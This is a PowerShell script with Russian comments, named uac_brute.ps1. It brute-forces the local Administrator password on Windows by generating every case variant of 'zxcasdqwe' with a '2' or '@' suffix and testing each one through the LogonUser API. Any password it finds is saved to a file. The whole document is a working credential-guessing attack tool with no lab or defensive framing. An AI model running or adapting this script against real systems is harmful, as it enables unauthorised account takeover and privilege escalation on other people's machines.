# uac_brute.ps1 — v2, с хвостом "2"/"@"
Add-Type @"
using System;
using System.Runtime.InteropServices;
public class LogonCheck {
    [DllImport("advapi32.dll", SetLastError=true, CharSet=CharSet.Unicode)]
    public static extern bool LogonUser(
        string lpszUsername, string lpszDomain, string lpszPassword,
        int dwLogonType, int dwLogonProvider, out IntPtr phToken);
    [DllImport("kernel32.dll")]
    public static extern bool CloseHandle(IntPtr hObject);

    public static bool Check(string user, string pass) {
        IntPtr hToken = IntPtr.Zero;
        bool ok = LogonUser(user, ".", pass, 2, 0, out hToken);
        if (hToken != IntPtr.Zero) CloseHandle(hToken);
        return ok;
    }
}
"@

$base   = "zxcasdqwe"
$tails  = @("2", "@")        # без шифта / shift+2 (US-раскладка)
$user   = "Administrator"

function Get-CaseVariations {
    param([string]$s)
    $n = $s.Length
    $results = New-Object System.Collections.Generic.List[string]
    for ($mask = 0; $mask -lt (1 -shl $n); $mask++) {
        $chars = New-Object char[] $n
        for ($i = 0; $i -lt $n; $i++) {
            $c = $s[$i]
            $chars[$i] = if (($mask -shr $i) -band 1) { [char]::ToUpper($c) } else { [char]::ToLower($c) }
        }
        $results.Add(-join $chars)
    }
    return $results
}

$caseVariants = Get-CaseVariations $base
$candidates = New-Object System.Collections.Generic.List[string]
foreach ($cv in $caseVariants) {
    foreach ($t in $tails) {
        $candidates.Add($cv + $t)
    }
}

# уникализация (на случай дублей)
$candidates = $candidates | Sort-Object -Unique
Write-Host "[Z] candidates: $($candidates.Count)" -ForegroundColor Cyan

$found = $null
$idx = 0
foreach ($pwd in $candidates) {
    $idx++
    Write-Progress -Activity "Bruteforcing $user" -Status "$idx / $($candidates.Count)" `
                   -PercentComplete (($idx / $candidates.Count) * 100)
    if ([LogonCheck]::Check($user, $pwd)) {
        $found = $pwd
        Write-Host "`n[+] MATCH: $pwd" -ForegroundColor Green
        break
    }
}
Write-Progress -Activity "Bruteforcing $user" -Completed

if ($found) {
    $found | Out-File -FilePath "found_password.txt" -Encoding UTF8
    Write-Host "[Z] saved -> found_password.txt" -ForegroundColor Green
} else {
    Write-Host "[Z] not found among $($candidates.Count) variants" -ForegroundColor Red
}
